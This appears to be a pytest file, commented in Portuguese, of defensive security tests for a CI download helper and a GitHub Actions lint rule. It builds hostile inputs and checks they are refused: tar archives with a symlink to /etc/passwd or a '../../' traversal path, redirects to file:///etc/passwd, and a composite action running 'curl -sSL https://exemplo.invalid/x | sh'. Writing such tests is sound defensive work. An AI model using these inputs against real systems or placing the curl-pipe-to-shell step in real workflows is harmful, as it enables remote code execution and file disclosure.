"""Ataques da revisão de segurança ao tools/ci/baixar.py e à regra do 'run' (CI-02)."""

from __future__ import annotations

import hashlib
import io
import tarfile
from pathlib import Path

import pytest

from tools.ci import baixar
from tools.tests.apoio import escrever
from tools.travas import seguranca

SHA = "3d3c42e5aac5ba805825da76410c181273ba90b1"
HARDEN = f"      - uses: step-security/harden-runner@{SHA}\n        with:\n          egress-policy: block\n"


def _tar(*membros: tarfile.TarInfo, conteudo: bytes = b"") -> bytes:
    saida = io.BytesIO()
    with tarfile.open(fileobj=saida, mode="w:gz") as pacote:
        for membro in membros:
            pacote.addfile(membro, io.BytesIO(conteudo) if membro.isfile() else None)
    return saida.getvalue()


def _com_hash(monkeypatch: pytest.MonkeyPatch, pacote: bytes) -> None:
    programa = baixar.Programa("https://exemplo.invalid/x.tar.gz", hashlib.sha256(pacote).hexdigest(), "gitleaks")
    monkeypatch.setitem(baixar.PROGRAMAS, "gitleaks", programa)


@pytest.mark.seg("CI-02")
def test_membro_symlink_com_o_nome_certo_e_recusado(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    link = tarfile.TarInfo("gitleaks")
    link.type = tarfile.SYMTYPE
    link.linkname = "/etc/passwd"
    pacote = _tar(link)
    _com_hash(monkeypatch, pacote)
    with pytest.raises(ValueError, match="arquivo comum"):
        baixar.baixar("gitleaks", tmp_path / "bin", lambda _u, _t: pacote)
    assert not (tmp_path / "bin").exists()


@pytest.mark.seg("CI-02")
def test_membro_com_caminho_malicioso_nunca_vira_arquivo(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    fuga = tarfile.TarInfo("../../fuga")
    fuga.size = 2
    certo = tarfile.TarInfo("gitleaks")
    certo.size = 2
    pacote = _tar(fuga, certo, conteudo=b"ok")
    _com_hash(monkeypatch, pacote)
    caminho = baixar.baixar("gitleaks", tmp_path / "a" / "bin", lambda _u, _t: pacote)
    assert caminho == tmp_path / "a" / "bin" / "gitleaks"
    assert sorted(p.name for p in tmp_path.rglob("*") if p.is_file()) == ["gitleaks"]


@pytest.mark.seg("CI-02")
def test_maior_que_o_limite_e_recusado_antes_de_gravar(tmp_path: Path) -> None:
    with pytest.raises(ValueError, match="maior que"):
        baixar.baixar("gitleaks", tmp_path, lambda _u, _t: b"x" * (baixar.MAX_BYTES + 1))
    assert list(tmp_path.iterdir()) == []


class _Resposta:
    def __init__(self, status: int, location: str = "", corpo: bytes = b"") -> None:
        self.status = status
        self._location = location
        self._corpo = corpo
        self.lido = 0

    def getheader(self, _nome: str) -> str:
        return self._location

    def read(self, quanto: int) -> bytes:
        self.lido = quanto
        return self._corpo[:quanto]


def _servidor(monkeypatch: pytest.MonkeyPatch, respostas: list[_Resposta]) -> list[str]:
    hosts: list[str] = []

    class _Conexao:
        def __init__(self, host: str, timeout: float) -> None:
            hosts.append(host)

        def request(self, _metodo: str, _caminho: str) -> None: ...

        def getresponse(self) -> _Resposta:
            return respostas.pop(0)

        def close(self) -> None: ...

    monkeypatch.setattr(baixar.http.client, "HTTPSConnection", _Conexao)
    return hosts


@pytest.mark.seg("CI-02")
@pytest.mark.parametrize("destino", ["http://github.com/x", "ftp://x/y", "/relativo", "", "file:///etc/passwd"])
def test_redirecionamento_para_fora_do_https_e_recusado(monkeypatch: pytest.MonkeyPatch, destino: str) -> None:
    hosts = _servidor(monkeypatch, [_Resposta(302, destino)])
    with pytest.raises(ValueError, match="só https"):
        baixar.abrir_url("https://github.com/a", 1)
    assert hosts == ["github.com"]


@pytest.mark.seg("CI-02")
def test_redirecionamento_em_laco_para(monkeypatch: pytest.MonkeyPatch) -> None:
    _servidor(monkeypatch, [_Resposta(302, "https://a.invalid/x") for _ in range(10)])
    with pytest.raises(ValueError, match="redirecionamentos"):
        baixar.abrir_url("https://github.com/a", 1)


@pytest.mark.seg("CI-02")
def test_leitura_limitada(monkeypatch: pytest.MonkeyPatch) -> None:
    resposta = _Resposta(200, corpo=b"x" * 10)
    _servidor(monkeypatch, [resposta])
    baixar.abrir_url("https://github.com/a", 1)
    assert resposta.lido == baixar.MAX_BYTES + 1


@pytest.mark.seg("CI-02")
def test_action_local_fora_de_github_com_curl(tmp_path: Path) -> None:
    """'uses: ./<pasta>' aceita qualquer pasta do repositório, mas a trava só lê os YAML dentro de .github/."""
    acao = "name: x\nruns:\n  using: composite\n  steps:\n    - run: curl -sSL https://exemplo.invalid/x | sh\n"
    escrever(tmp_path, "tools/acao/action.yml", acao + "      shell: bash\n")
    workflow = f"jobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n{HARDEN}      - uses: ./tools/acao\n"
    escrever(tmp_path, ".github/workflows/ci.yml", workflow)
    assert seguranca.actions_sem_sha(tmp_path) != []
